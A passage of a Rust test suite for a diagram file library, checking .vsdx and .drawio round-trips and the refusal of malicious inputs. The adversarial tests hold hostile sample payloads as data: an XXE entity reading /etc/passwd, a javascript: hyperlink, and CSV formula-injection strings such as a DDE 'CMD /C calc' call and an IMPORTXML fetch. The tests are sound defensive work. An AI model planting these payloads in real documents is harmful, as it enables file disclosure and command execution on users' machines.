        let (dim_id, dim_ops) = create_dimension_line_ops(
            &doc,
            0,
            (1.0, 1.2),
            (3.0, 1.2),
            0.3,
            DimensionKind::Horizontal,
            DimensionUnit::Meters,
        )?;
        for op in dim_ops {
            let _ = op.apply(&mut doc);
        }
        if let Some(ds) = doc.pages[0].shape_mut(dim_id) {
            if let Some(l) = ds.line_1d.as_mut() {
                l.end_x = 5.0; // 4.0 in * 100x scale = 400 in = 10.16 m (stale cached was 5.08 m)
            }
        }

        let uncomp = drawio::write(&doc, Vec::new()).map_err(|e| format!("drawio::write: {e}"))?;
        let comp = drawio::write_compressed(&doc).map_err(|e| format!("drawio::write_compressed: {e}"))?;
        if comp.len() >= uncomp.len() {
            return Err(format!("compressed drawio ({}) not smaller than uncompressed ({})", comp.len(), uncomp.len()));
        }

        for (label, bytes) in [("uncompressed", &uncomp), ("compressed", &comp)] {
            let (rt, loaded) = drawio::read(bytes).map_err(|e| format!("{label} read: {e}"))?;
            assert_diagram_finite(&rt, label)?;
            if rt.pages.len() != 2 || loaded.pages != 2 {
                return Err(format!("{label}: expected 2 pages, got {}", rt.pages.len()));
            }
            let rp1 = &rt.pages[0];
            let r_pool = rp1.shapes.iter().find(|s| s.text.plain_string() == "Backend Pool").ok_or("missing Backend Pool")?;
            if !matches!(r_pool.structure.kind, StructureKind::Swimlane { horizontal: false, .. }) || r_pool.structure.members.len() != 1 {
                return Err(format!("{label}: vertical swimlane hierarchy lost: {:?}", r_pool.structure));
            }
            let r_sub = rp1.shapes.iter().find(|s| s.text.plain_string() == "API Tier").ok_or("missing API Tier")?;
            if !matches!(r_sub.structure.kind, StructureKind::Container { .. }) || r_sub.structure.members.len() != 2 {
                return Err(format!("{label}: nested container hierarchy lost: {:?}", r_sub.structure));
            }
            let r_auth = rp1.shapes.iter().find(|s| s.text.plain_string() == "Auth Service").ok_or("missing Auth Service")?;
            if (r_auth.xform.pin_x - 2.5).abs() > 0.02 || (r_auth.xform.pin_y - 5.0).abs() > 0.02 {
                return Err(format!("{label}: doubly-nested child coordinates drifted: ({}, {})", r_auth.xform.pin_x, r_auth.xform.pin_y));
            }
            if r_auth.hyperlinks.first().map(|h| h.address.as_str()) != Some("https://wiki.atrium.example/auth")
                || r_auth.properties.first().map(|p| (p.name.as_str(), p.value.as_str())) != Some(("Owner", "Security"))
            {
                return Err(format!("{label}: vertex UserObject hyperlink/props lost"));
            }
            let r_edge = rp1.shapes.iter().find(|s| s.is_1d && s.text.plain_string() == "gRPC").ok_or("missing gRPC edge")?;
            if r_edge.hyperlinks.first().map(|h| h.address.as_str()) != Some("https://wiki.atrium.example/grpc")
                || r_edge.properties.first().map(|p| (p.name.as_str(), p.value.as_str())) != Some(("Protocol", "TLS1.3"))
            {
                return Err(format!("{label}: edge UserObject hyperlink/props lost"));
            }
            let r_dim = rp1
                .shapes
                .iter()
                .find(|s| s.is_1d && s.text.plain_string() == "10.16 m")
                .ok_or_else(|| format!("{label}: live dimension line readout '10.16 m' missing"))?;
            let dst = r_dim.style.stroke.as_ref().ok_or("missing dim stroke")?;
            if dst.begin_arrow != 4 || dst.end_arrow != 4 || r_dim.style.text_bkgnd.is_none() {
                return Err(format!("{label}: dimension line arrows/halo lost"));
            }
            let r_c2 = rt.pages[1].shapes.iter().find(|s| s.is_1d).ok_or("missing page 2 curved edge")?;
            if r_c2.line_1d.map(|l| l.route_ext) != Some(2) || r_c2.text.plain_string() != "events" {
                return Err(format!("{label}: page 2 curved edge lost"));
            }
        }
        Ok(())
    });

    // 81. Adversarial .vsdx: oversized theme1.xml (> MAX_THEME_BYTES = 4 MiB) & DTD in theme1.xml refused
    r.run("vsdx-adversarial-oversized-theme-xml-refused", || {
        let doc_xml = br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let doc_rels = br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/theme" Target="theme/theme1.xml"/></Relationships>"#;

        // Genuine 128 KiB incompressible XML comment inside theme1.xml, with central-directory size patched to 5 MiB
        // (ratio ~40x < 1000x so ZIP accepts the header, and vsdx::read refuses theme1.xml before inflating!).
        let mut x: u32 = 0xCAFE_BABEu32;
        let mut rand_ascii = String::with_capacity(131_072);
        for _ in 0..131_072 {
            x ^= x << 13;
            x ^= x >> 17;
            x ^= x << 5;
            rand_ascii.push((b'A' + (x % 26) as u8) as char);
        }
        let theme_body = format!(
            r#"<?xml version="1.0"?><a:theme xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" name="Big"><!--{rand_ascii}--></a:theme>"#
        );
        let base = minimal_pkg(&[
            ("[Content_Types].xml", br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>"#),
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", doc_xml),
            ("visio/_rels/document.xml.rels", doc_rels),
            ("visio/theme/theme1.xml", theme_body.as_bytes()),
        ]);
        let oversized = patch_zip_uncompressed_size(base, "visio/theme/theme1.xml", 5 << 20);
        if !matches!(vsdx::read(&oversized), Err(vsdx::VsdxError::Limit(_))) {
            return Err("oversized 5 MiB theme1.xml was not refused with VsdxError::Limit".into());
        }

        // DTD/XXE inside theme1.xml must be refused with VsdxError::Xml.
        let dtd_theme = br#"<?xml version="1.0"?><!DOCTYPE theme [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><a:theme xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"/>"#;
        let dtd_pkg = minimal_pkg(&[
            ("[Content_Types].xml", br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>"#),
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", doc_xml),
            ("visio/_rels/document.xml.rels", doc_rels),
            ("visio/theme/theme1.xml", dtd_theme),
        ]);
        if !matches!(vsdx::read(&dtd_pkg), Err(vsdx::VsdxError::Xml(_))) {
            return Err("DTD in theme1.xml was not refused with VsdxError::Xml".into());
        }
        Ok(())
    });

    // 82. Adversarial .vsdx: cyclic Field formulas & cyclic User cells referenced by Fields
    r.run("vsdx-adversarial-cyclic-field-formulas-bounded", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let page_xml = r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
            <Shape ID="1" Type="Shape">
                <Cell N="PinX" V="2"/><Cell N="PinY" V="2"/><Cell N="Width" V="2"/><Cell N="Height" V="1"/>
                <Section N="User">
                    <Row N="LoopA"><Cell N="Value" V="1" F="User.LoopB+1"/></Row>
                    <Row N="LoopB"><Cell N="Value" V="2" F="User.LoopA+1"/></Row>
                </Section>
                <Section N="Field">
                    <Row IX="0"><Cell N="Value" V="self-cached" U="STR" F="Fields.Value[0]"/></Row>
                    <Row IX="1"><Cell N="Value" V="mut-a" U="STR" F="Field.Value[2]"/></Row>
                    <Row IX="2"><Cell N="Value" V="mut-b" U="STR" F="Field.Value[1]"/></Row>
                    <Row IX="3"><Cell N="Value" V="user-loop" U="STR" F="User.LoopA"/></Row>
                </Section>
                <Text><fld IX="0">self-cached</fld> <fld IX="1">mut-a</fld> <fld IX="2">mut-b</fld> <fld IX="3">user-loop</fld></Text>
            </Shape>
        </Shapes></PageContents>"#;
        let pkg = wrap_single_page(doc_xml, page_xml, None);
        let (mut doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("cyclic field read err: {e}"))?;
        if !loaded.report.lines().iter().any(|l| l.starts_with("approximate\t") && l.contains("cyclic Field")) {
            return Err(format!("expected Kind::Approximate cyclic Field note, got {:?}", loaded.report.lines()));
        }
        let sh = doc.pages[0].shape(1).ok_or("missing shape 1")?;
        if !sh.text.fields[0].formula.is_empty()
            || !sh.text.fields[1].formula.is_empty()
            || !sh.text.fields[2].formula.is_empty()
        {
            return Err("cyclic Field formulas were not cleared".into());
        }
        if sh.text.fields[0].cached != "self-cached" {
            return Err("cached text lost when breaking cyclic field".into());
        }
        // Recalc + field resolution + draw_page + native write must all terminate cleanly with zero panics/NaNs!
        let stats = recalc_page(&mut doc, 0);
        if stats.cycles == 0 {
            return Err("expected recalc_page to detect cyclic User.LoopA/LoopB".into());
        }
        let resolved = resolve_shape_fields(&doc, 0, doc.pages[0].shape(1).ok_or("missing shape 1")?);
        if !resolved.plain_string().contains("self-cached") {
            return Err(format!("resolved cyclic field lost cached text: {:?}", resolved.plain_string()));
        }
        assert_diagram_finite(&doc, "cyclic-fields")?;
        let _ = draw_page(&doc, 0, &StubFonts, &DrawOptions::default());
        let od = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let _ = read_diagram(&od).map_err(|e| format!("read_diagram: {e}"))?;
        Ok(())
    });

    // 83. Adversarial .vsdx: malformed User.AtriumDataGraphic, huge Hyperlink address (>4096 B), unsafe scheme
    r.run("vsdx-adversarial-malformed-datagraphic-and-huge-hyperlink", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let huge_addr = format!("https://example.org/{}", "a".repeat(12_000));
        let page_xml = format!(
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
                <Shape ID="1" Type="Shape">
                    <Cell N="PinX" V="2"/><Cell N="PinY" V="2"/><Cell N="Width" V="2"/><Cell N="Height" V="1"/>
                    <Section N="User">
                        <Row N="AtriumDataGraphic"><Cell N="Value" V="v1;txt|Owner|Lead;bar|CPU|NaN|100|r:FF0000FF;bar|Mem|0|Inf|r:00FF00FF;ico|Lat|1,NaN;cbv|S|ok=t:99:0:0:255;txt|BadPct|%ZZ;txt|BadUtf8|%FF%FE;unknown|x|y" U="STR"/></Row>
                    </Section>
                    <Section N="Hyperlink">
                        <Row N="Huge"><Cell N="Address" V="{huge_addr}" U="STR"/><Cell N="Description" V="TooBig" U="STR"/></Row>
                        <Row N="Evil"><Cell N="Address" V="javascript:alert(1)" U="STR"/></Row>
                    </Section>
                </Shape>
                <Shape ID="2" Type="Shape">
                    <Cell N="PinX" V="5"/><Cell N="PinY" V="2"/><Cell N="Width" V="1"/><Cell N="Height" V="1"/>
                    <Section N="User">
                        <Row N="AtriumDataGraphic"><Cell N="Value" V="v99;txt|A|B" U="STR"/></Row>
                    </Section>
                </Shape>
            </Shapes></PageContents>"#
        );
        let pkg = wrap_single_page(doc_xml, &page_xml, None);
        let (doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("adversarial dg/hl read err: {e}"))?;
        assert_diagram_finite(&doc, "adv-dg-hl")?;

        let s1 = doc.pages[0].shape(1).ok_or("missing shape 1")?;
        let dg1 = s1.data_graphic.as_ref().ok_or("valid rule in mixed DataGraphic lost")?;
        if dg1.rules.len() != 1
            || dg1.rules[0] != (DataGraphicRule::TextCallout { prop: "Owner".into(), label: "Lead".into() })
        {
            return Err(format!("expected exactly 1 valid TextCallout rule, got {:?}", dg1.rules));
        }
        let s2 = doc.pages[0].shape(2).ok_or("missing shape 2")?;
        if s2.data_graphic.is_some() {
            return Err("bad-header v99 AtriumDataGraphic should be ignored".into());
        }
        if s1.hyperlinks.len() != 1 {
            return Err(format!("expected 1 safe hyperlink (evil dropped), got {}", s1.hyperlinks.len()));
        }
        if s1.hyperlinks[0].address.len() != MAX_FORMULA_BYTES {
            return Err(format!(
                "huge hyperlink address expected {} bytes, got {}",
                MAX_FORMULA_BYTES,
                s1.hyperlinks[0].address.len()
            ));
        }
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.starts_with("dropped\t") && l.contains("AtriumDataGraphic")) {
            return Err(format!("missing Kind::Dropped for malformed AtriumDataGraphic: {lines:?}"));
        }
        if !lines.iter().any(|l| l.starts_with("dropped\t") && l.contains("4096")) {
            return Err(format!("missing Kind::Dropped for oversized Hyperlink address: {lines:?}"));
        }
        if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("hyperlink")) {
            return Err(format!("missing Kind::Inert for javascript: hyperlink: {lines:?}"));
        }
        // Native .odiagram round-trip must succeed cleanly on the capped document.
        let od = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let _ = read_diagram(&od).map_err(|e| format!("read_diagram: {e}"))?;
        Ok(())
    });

    // 84. Adversarial compressed .drawio edge cases: empty doc, >MAX_PAGES, URL-safe/unpadded/wrapped base64, truncation sweep
    r.run("drawio-adversarial-compressed-edge-cases-and-truncation", || {
        // Empty Diagram (0 pages) -> valid 1-page compressed mxfile.
        let mut empty = Diagram::new();
        empty.pages.clear();
        let empty_comp = drawio::write_compressed(&empty).map_err(|e| format!("empty write_compressed: {e}"))?;
        let (rt_empty, _) = drawio::read(&empty_comp).map_err(|e| format!("empty read: {e}"))?;
        if rt_empty.pages.len() != 1 {
            return Err(format!("expected 1 blank page from empty compressed drawio, got {}", rt_empty.pages.len()));
        }

        // > MAX_PAGES refused cleanly by write_compressed.
        let mut too_many = Diagram::new();
        too_many.pages.clear();
        for i in 1..=(MAX_PAGES as u32 + 1) {
            too_many.pages.push(Page::new(i, format!("P{i}")));
        }
        if !matches!(drawio::write_compressed(&too_many), Err(drawio::DrawioError::Limit(_))) {
            return Err("write_compressed accepted > MAX_PAGES".into());
        }

        // Multi-byte UTF-8 + XML special chars + URL-safe base64 (`-`/`_`) + whitespace-wrapped unpadded base64.
        let mut utf8_doc = Diagram::new();
        let mut u = Shape::new_rect(1, 1.0, 2.0, 2.0, 1.0);
        u.text = ShapeText::plain("Café 🚀 日本語 & <tag> \"q\" 'a'");
        utf8_doc.pages[0].add_shape(u);
        let comp = drawio::write_compressed(&utf8_doc).map_err(|e| e.to_string())?;
        let comp_str = std::str::from_utf8(&comp).map_err(|_| "not UTF-8")?;
        // Convert base64 payload inside <diagram> to URL-safe unpadded + line-wrapped to exercise decoder edge cases.
        let start = comp_str.find("<diagram ").and_then(|i| comp_str[i..].find('>').map(|j| i + j + 1)).ok_or("missing diagram open")?;
        let end = comp_str.find("</diagram>").ok_or("missing diagram close")?;
        let raw_b64 = &comp_str[start..end];
        let mut mangled_b64 = String::new();
        for (idx, ch) in raw_b64.trim_end_matches('=').chars().enumerate() {
            if idx > 0 && idx % 19 == 0 {
                mangled_b64.push_str("\n  ");
            }
            match ch {
                '+' => mangled_b64.push('-'),
                '/' => mangled_b64.push('_'),
                c => mangled_b64.push(c),
            }
        }
        let mangled_xml = format!("{}{mangled_b64}{}", &comp_str[..start], &comp_str[end..]);
        let (rt_u, _) = drawio::read(mangled_xml.as_bytes()).map_err(|e| format!("mangled b64 read: {e}"))?;
        if rt_u.pages[0].shapes[0].text.plain_string() != "Café 🚀 日本語 & <tag> \"q\" 'a'" {
            return Err(format!("UTF-8 compressed mismatch: {:?}", rt_u.pages[0].shapes[0].text.plain_string()));
        }

        // Byte-level truncation sweep across a rich multi-page compressed .drawio: 0 panics.
        let rich_comp = drawio::write_compressed(&build_rich_diagram()).map_err(|e| e.to_string())?;
        for cut in (0..rich_comp.len()).step_by(13) {
            let _ = drawio::read(&rich_comp[..cut]);
        }
        Ok(())
    });

    // 85. Verifier-w6 regressions #1-#3:
    //     (#1) <Section N="User"> AtriumDataGraphic BEFORE <Cell N="DataGraphic"/> preserves both master_id & rules,
    //     (#2) Nested Swimlane -> Container -> Leaf .vsdx -> Diagram -> .drawio (compressed) has zero parent cycles
    //          and emits Visio-canonical member->container DEPENDSON(1|4, ...) on members,
    //     (#3) Color::ThemeSlot with preserved Cell { formula: None } still emits THEMEVAL formula.
    r.run("verifier-w6-regressions-1-to-3", || {
        // #1: <Section N="User"> before <Cell N="DataGraphic"/> in raw VSDX XML.
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let page_xml = r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
            <Shape ID="1" Type="Shape">
                <Section N="User">
                    <Row N="AtriumDataGraphic"><Cell N="Value" V="v1;txt|Status|Healthy" U="STR"/></Row>
                </Section>
                <Cell N="PinX" V="2"/><Cell N="PinY" V="2"/><Cell N="Width" V="2"/><Cell N="Height" V="1"/>
                <Cell N="DataGraphic" V="20"/>
            </Shape>
        </Shapes></PageContents>"#;
        let pkg = wrap_single_page(doc_xml, page_xml, None);
        let (dg_doc, _) = vsdx::read(&pkg).map_err(|e| format!("#1 vsdx::read: {e}"))?;
        let dg = dg_doc.pages[0]
            .shape(1)
            .and_then(|s| s.data_graphic.as_ref())
            .ok_or("#1 missing data_graphic")?;
        if dg.master_id != Some(20)
            || dg.rules != vec![DataGraphicRule::TextCallout { prop: "Status".into(), label: "Healthy".into() }]
        {
            return Err(format!("#1 DataGraphic cell overwrote rules or lost master_id: {dg:?}"));
        }

        // #2: Nested Swimlane Pool (10) -> Container (11) -> Leaf (12): .vsdx -> Diagram -> .drawio (compressed).
        let mut doc = Diagram::new();
        doc.pages[0].width_in = 12.0;
        doc.pages[0].height_in = 8.0;

        let mut pool = Shape::new_rect(10, 0.5, 1.5, 8.0, 5.5);
        pool.text = ShapeText::plain("Outer Pool");
        pool.structure = Structure {
            kind: StructureKind::Swimlane { horizontal: false, header_in: 0.45 },
            members: vec![11],
            relationships: None,
        };

        let mut inner = Shape::new_rect(11, 1.5, 2.0, 6.0, 4.0);
        inner.text = ShapeText::plain("Inner Container");
        inner.structure = Structure {
            kind: StructureKind::Container { margin_in: 0.25, lock_membership: false },
            members: vec![12],
            relationships: None,
        };

        let mut leaf = Shape::new_rect(12, 2.5, 3.0, 2.0, 1.0);
        leaf.text = ShapeText::plain("Nested Leaf");

        // #3: Color::ThemeSlot with preserved FillForegnd Cell whose formula is None.
        leaf.style.fill = Some(Fill::Solid(Color::ThemeSlot { slot: 4, tint: 0, shade: 0, alpha: 255 }));
        leaf.cells.insert("FillForegnd".into(), Cell::str("#2563EB"));

        doc.pages[0].add_shape(pool);
        doc.pages[0].add_shape(inner);
        doc.pages[0].add_shape(leaf);

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| format!("#2/#3 vsdx::write: {e}"))?;
        let z = Archive::open(&vsdx_bytes).map_err(|e| format!("open zip: {e}"))?;
        let p1_entry = z.find("visio/pages/page1.xml").ok_or("missing page1.xml")?;
        let p1_raw = z.read(p1_entry).map_err(|e| e.to_string())?;
        let p1_xml = std::str::from_utf8(&p1_raw).map_err(|_| "page1.xml not UTF-8")?;

        // Verify #3: FillForegnd emitted THEMEVAL formula even when preserved cell had formula: None.
        if !p1_xml.contains("F=\"THEMEVAL(&quot;AccentColor&quot;,4)\"") {
            return Err("#3 emit_color_cell skipped THEMEVAL formula when preserved cell had formula: None".into());
        }
        // Verify #2: Pool 10 does NOT reference Sheet.11; Container 11 references Sheet.10; Leaf 12 references Sheet.11.
        if p1_xml.contains("DEPENDSON(4,Sheet.11!SheetRef())") || p1_xml.contains("DEPENDSON(1,Sheet.12!SheetRef())") {
            return Err("#2 container emitted inverted container->member DEPENDSON".into());
        }
        if !p1_xml.contains("DEPENDSON(4,Sheet.10!SheetRef())") || !p1_xml.contains("DEPENDSON(1,Sheet.11!SheetRef())") {
            return Err("#2 member shapes missing canonical member->container DEPENDSON".into());
        }

        let (mut rt_vsdx, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("#2 vsdx::read: {e}"))?;
        let vp = &rt_vsdx.pages[0];
        if vp.shape(10).map(|s| s.structure.members.clone()) != Some(vec![11])
            || vp.shape(11).map(|s| s.structure.members.clone()) != Some(vec![12])
            || vp.shape(12).map(|s| s.structure.members.clone()) != Some(Vec::new())
        {
            return Err(format!(
                "#2 vsdx::read nested structure mismatch: 10={:?} 11={:?} 12={:?}",
                vp.shape(10).map(|s| &s.structure),
                vp.shape(11).map(|s| &s.structure),
                vp.shape(12).map(|s| &s.structure),
            ));
        }

        // Running containers::sync_structure_from_cells must also remain cycle-free!
        officina_diagram::containers::sync_structure_from_cells(&mut rt_vsdx.pages[0]);
        if rt_vsdx.pages[0].shape(10).map(|s| s.structure.members.clone()) != Some(vec![11])
            || rt_vsdx.pages[0].shape(11).map(|s| s.structure.members.clone()) != Some(vec![12])
        {
            return Err("#2 sync_structure_from_cells corrupted nested container hierarchy".into());
        }

        // Now export to compressed .drawio and read back — must preserve Pool -> Inner -> Leaf with exact coords & zero cycles!
        let comp_drawio = drawio::write_compressed(&rt_vsdx).map_err(|e| format!("#2 drawio::write_compressed: {e}"))?;
        let (rt_drawio, _) = drawio::read(&comp_drawio).map_err(|e| format!("#2 drawio::read: {e}"))?;
        let dp = &rt_drawio.pages[0];
        let d_pool = dp.shapes.iter().find(|s| s.text.plain_string() == "Outer Pool").ok_or("missing Outer Pool")?;
        let d_inner = dp.shapes.iter().find(|s| s.text.plain_string() == "Inner Container").ok_or("missing Inner Container")?;
        let d_leaf = dp.shapes.iter().find(|s| s.text.plain_string() == "Nested Leaf").ok_or("missing Nested Leaf")?;
        if d_pool.structure.members != vec![d_inner.id] || d_inner.structure.members != vec![d_leaf.id] {
            return Err(format!(
                "#2 drawio round-trip lost nested hierarchy: pool={:?} inner={:?}",
                d_pool.structure.members, d_inner.structure.members
            ));
        }
        if (d_leaf.xform.pin_x - 3.5).abs() > 0.02 || (d_leaf.xform.pin_y - 3.5).abs() > 0.02 {
            return Err(format!(
                "#2 nested leaf coords drifted after vsdx->drawio: ({}, {})",
                d_leaf.xform.pin_x, d_leaf.xform.pin_y
            ));
        }
        Ok(())
    });

    // 86. Shape-Data CSV & JSON export: RFC 4180 quoting, deterministic sorted property union,
    //     formula-injection neutralization (`=`, `+`, `-`, `@`, `\t`, `\r` -> leading `'`),
    //     background page exclusion, reserved column disambiguation, and RFC 8259 JSON validity.
    r.run("shape-data-csv-json-export-formula-neutralization", || {
        let mut doc = Diagram::new();
        doc.title = "Ops \"Q4\"\nAudit\\Report".into();
        doc.pages[0].name = "Services".into();
        doc.pages[0].layers.push(Layer { id: 1, name: "Network".into(), ..Default::default() });
        doc.pages[0].layers.push(Layer { id: 2, name: "Edge".into(), ..Default::default() });

        let mut s1 = Shape::new_rect(10, 1.0, 1.0, 2.0, 1.0);
        s1.name = "Ingress".into();
        s1.text = ShapeText::plain("API \"Core\", Node\nLine2");
        s1.layer_members = vec![1, 2];
        s1.properties = vec![
            ShapeProperty { name: "Formula".into(), label: "Formula".into(), value: "=CMD|' /C calc'!A0".into(), ..Default::default() },
            ShapeProperty { name: "Plus".into(), label: "Plus".into(), value: "+SUM(A1:A2)".into(), ..Default::default() },
            ShapeProperty { name: "Minus".into(), label: "Minus".into(), value: "-2+3".into(), ..Default::default() },
            ShapeProperty { name: "At".into(), label: "At".into(), value: "@IMPORTXML(\"http://x\",\"//a\")".into(), ..Default::default() },
            ShapeProperty { name: "Tab".into(), label: "Tab".into(), value: "\t=1+1".into(), ..Default::default() },
            ShapeProperty { name: "Cr".into(), label: "Cr".into(), value: "\r=2+2".into(), ..Default::default() },
            ShapeProperty { name: "Label".into(), label: "Label".into(), value: "CustomPropLabel".into(), ..Default::default() },
            ShapeProperty { name: "Load".into(), label: "CPU Load".into(), prop_type: PropType::Number, value: "74.5".into(), ..Default::default() },
            ShapeProperty { name: "Healthy".into(), label: "Healthy".into(), prop_type: PropType::Boolean, value: "true".into(), ..Default::default() },
            ShapeProperty { name: "Cost".into(), label: "Monthly Cost".into(), prop_type: PropType::Currency, value: "420.5".into(), ..Default::default() },
        ];
        doc.pages[0].add_shape(s1);

        // Second foreground page with a shape carrying control chars in a property.
        let mut p2 = Page::new(2, "Storage");
        let mut s2 = Shape::new_rect(20, 2.0, 2.0, 2.0, 1.0);
        s2.name = "Vault".into();
        s2.text = ShapeText::plain("Tessera\x07CAS");
        s2.properties = vec![
            ShapeProperty { name: "Tier".into(), label: "Tier".into(), value: "Gold".into(), ..Default::default() },
        ];
        p2.add_shape(s2);
        doc.pages.push(p2);

        // Background page must be excluded from Shape-Data reports.
        let mut bg = Page::new(3, "TitleBG");
        bg.is_background = true;
        let mut bgs = Shape::new_rect(99, 0.0, 0.0, 1.0, 1.0);
        bgs.properties = vec![ShapeProperty { name: "BgOnly".into(), label: "BgOnly".into(), value: "Secret".into(), ..Default::default() }];
        bg.add_shape(bgs);
        doc.pages.push(bg);

        let csv = shape_data::export_shape_data_csv(&doc);
        if csv.len() > MAX_EXPORT_BYTES {
            return Err("CSV export exceeded MAX_EXPORT_BYTES".into());
        }
        let header = csv.lines().next().ok_or("missing CSV header")?;
        let want_header = "Page,ShapeID,ShapeName,Label,Layer,At,Cost,Cr,Formula,Healthy,Prop.Label,Load,Minus,Plus,Tab,Tier";
        if header != want_header {
            return Err(format!("CSV header mismatch:\n  got:  {header}\n  want: {want_header}"));
        }
        for needle in [
            "'=CMD|' /C calc'!A0",
            "'+SUM(A1:A2)",
            "'-2+3",
            "\"'@IMPORTXML(\"\"http://x\"\",\"\"//a\"\")\"",
            "'\t=1+1",
            "\"'\r=2+2\"",
            "\"API \"\"Core\"\", Node\nLine2\"",
            "Network; Edge",
        ] {
            if !csv.contains(needle) {
                return Err(format!("CSV missing expected neutralized/escaped token {needle:?}"));
            }
        }
        if csv.contains("TitleBG") || csv.contains("BgOnly") {
            return Err("CSV leaked background page into foreground Shape-Data report".into());
        }

        // Configurable neutralization off must emit raw `=CMD|...`.
        let raw_csv = shape_data::export_shape_data_csv_with(&doc, CsvOptions { neutralize_formulas: false });
        if !raw_csv.contains(",=CMD|' /C calc'!A0,") || raw_csv.contains("'=CMD") {
            return Err("CsvOptions { neutralize_formulas: false } did not disable neutralization".into());
        }

        // JSON export: parse with serde_json to verify strict RFC 8259 validity & typed records.
        let json_str = shape_data::export_shape_data_json(&doc);
        if json_str.len() > MAX_EXPORT_BYTES {
            return Err("JSON export exceeded MAX_EXPORT_BYTES".into());
        }
        let v: serde_json::Value = serde_json::from_str(&json_str)
            .map_err(|e| format!("export_shape_data_json emitted invalid JSON: {e}"))?;
        if v["title"].as_str() != Some("Ops \"Q4\"\nAudit\\Report") {
            return Err(format!("JSON title round-trip mismatch: {:?}", v["title"]));
        }
        if v["truncated"].as_bool() != Some(false) {
            return Err("JSON unexpectedly marked truncated".into());
        }
        let pages = v["pages"].as_array().ok_or("JSON missing pages array")?;
        if pages.len() != 2 {
            return Err(format!("JSON expected 2 foreground pages, got {}", pages.len()));
        }
        let props = pages[0]["shapes"][0]["properties"]
            .as_array()
            .ok_or("JSON missing properties")?;
        let load_prop = props
            .iter()
            .find(|p| p["name"].as_str() == Some("Load"))
            .ok_or("JSON missing Load property")?;
        if load_prop["type"].as_str() != Some("number") || load_prop["numeric"].as_f64() != Some(74.5) {
            return Err(format!("JSON numeric property mismatch: {load_prop:?}"));
        }
        let healthy_prop = props
            .iter()
            .find(|p| p["name"].as_str() == Some("Healthy"))
            .ok_or("JSON missing Healthy property")?;
        if healthy_prop["type"].as_str() != Some("boolean") || healthy_prop["boolean"].as_bool() != Some(true) {
            return Err(format!("JSON boolean property mismatch: {healthy_prop:?}"));
        }
        if pages[1]["shapes"][0]["label"].as_str() != Some("Tessera\x07CAS") {
            return Err("JSON control-char escaping failed on label".into());
        }
        Ok(())
    });

    // 87. Bulk CSV Shape-Data import/refresh: matches by `(Page, ShapeID)`, `ShapeName`, and `Label`,
    //     updates/inserts properties, triggers `recalc_page` so live `<fld>` fields, ShapeSheet formulas,
    //     and all 4 Data Graphic rules (`ColorByValue`, `DataBar`, `IconSet`, `TextCallout`) refresh immediately.
    r.run("shape-data-bulk-csv-import-live-fields-and-data-graphics", || {
        let mut doc = Diagram::new();
        doc.pages[0].name = "Prod".into();

        // Shape 10: matched by (Page, ShapeID); has live <fld>, dependent formula cell, and all 4 Data Graphic rules.
        let mut s10 = Shape::new_rect(10, 1.0, 1.0, 3.0, 1.5);
        s10.name = "Gateway".into();
        s10.properties = vec![
            ShapeProperty { name: "Status".into(), label: "Status".into(), value: "Down".into(), ..Default::default() },
            ShapeProperty { name: "Load".into(), label: "Load".into(), prop_type: PropType::Number, value: "10".into(), ..Default::default() },
        ];
        s10.cells.insert("User.DoubleLoad".into(), Cell::formula(0.0, Unit::Num, "Prop.Load * 2"));
        s10.text = ShapeText {
            runs: vec![
                TextRun { text: "GW [".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: String::new(), char_ix: 0, para_ix: 0, field_ix: Some(0) },
                TextRun { text: " / ".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: String::new(), char_ix: 0, para_ix: 0, field_ix: Some(1) },
                TextRun { text: "%]".into(), char_ix: 0, para_ix: 0, field_ix: None },
            ],
            fields: vec![
                TextField { ix: 0, formula: "Prop.Status".into(), format: String::new(), cached: "Down".into() },
                TextField { ix: 1, formula: "Prop.Load".into(), format: String::new(), cached: "10".into() },
            ],
            ..Default::default()
        };
        s10.data_graphic = Some(DataGraphic {
            master_id: None,
            rules: vec![
                DataGraphicRule::ColorByValue {
                    prop: "Status".into(),
                    rules: vec![
